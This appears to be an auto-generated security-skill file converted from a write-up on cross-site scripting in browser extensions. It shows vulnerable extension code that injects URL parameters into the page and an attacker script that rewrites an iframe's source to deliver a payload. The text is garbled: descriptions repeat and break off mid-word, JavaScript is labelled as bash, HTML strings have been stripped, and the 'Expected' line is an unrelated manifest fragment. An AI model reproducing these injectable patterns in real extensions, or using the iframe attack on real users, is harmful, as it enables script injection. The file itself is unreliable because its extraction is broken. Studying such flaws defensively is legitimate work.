---
id: challenge-browext-xss-example-866661
name: BrowExt - XSS Example
description: In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful script: An overly permissive Content Security Policy such as: allows the execution of JavaScript, making 
category: web
triggers: [browext - xss example, xss, unknown, browext, example]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-8489e96125ff
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# BrowExt - XSS Example

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8489e96125ff.json` (`TECH-2139054BE7346E7D`)
**Source validation:** `imported`

## When to use

- BrowExt - XSS Example
- xss
- Unknown

## Steps

### 1. Cross-Site Scripting (XSS) through Iframe

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful scrip

```bash
chrome.storage.local.get("message", result => {
  let constructedURL = chrome.runtime.getURL("message.html") +
    "?content=" + encodeURIComponent(result.message) +
    "&redirect=https://example.net/details";
  frame.src = constructedURL;
});
```

### 2. Cross-Site Scripting (XSS) through Iframe (command 2)

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful scrip

```bash
$(document).ready(() => {
  let urlParams = new URLSearchParams(window.location.search);
  let userContent = urlParams.get("content");
  $(document.body).html(`${userContent} Details`);
  $('#detailBtn').on('click', () => {
    let destinationURL = urlParams.get("redirect");
    chrome.tabs.create({ url: destinationURL });
  });
});
```

### 3. Cross-Site Scripting (XSS) through Iframe (command 3)

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful scrip

```bash
setTimeout(() => {
  let targetFrame = document.querySelector("iframe").src;
  let baseURL = targetFrame.split('?')[0];
  let xssPayload = "";
  let maliciousURL = `${baseURL}?content=${encodeURIComponent(xssPayload)}`;

  document.querySelector("iframe").src = maliciousURL;
}, 1000);
```

### 4. DOM-based XSS + ClickJacking

This example was taken from the original post writeup. The core issue arises from a DOM-based Cross-site Scripting (XSS) vulnerability located in /html/bookmarks.html. The problematic JavaScript, part of bookmarks.js, is detailed below: This snippet fetches the value from the txtName input field and uses string concatenation to generate HTML, which is then appended to the DOM using jQuery’s .append() function. Typically, the Chrome extension's Content Security Policy (CSP) would prevent such vul

```bash
$('#btAdd').on('click', function() {
    var bookmarkName = $('#txtName').val();
    if ($('.custom-button .label').filter(function() {
        return $(this).text() === bookmarkName;
    }).length) return false;

    var bookmarkItem = $('');
    bookmarkItem.html('' + bookmarkName + '');
    bookmarkItem.append('x');
    bookmarkItem.attr('data-title', bookmarkName);
    bookmarkItem.data('timestamp', (new Date().getTime()));
    $('section.bookmark-container .existing-items').append(bookmarkItem);
    persistData();
});
```

**Expected:** "web_accessible_resources": [ "html/bookmarks.html", "dist/*", "assets/*", "font/*", [...] ],

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
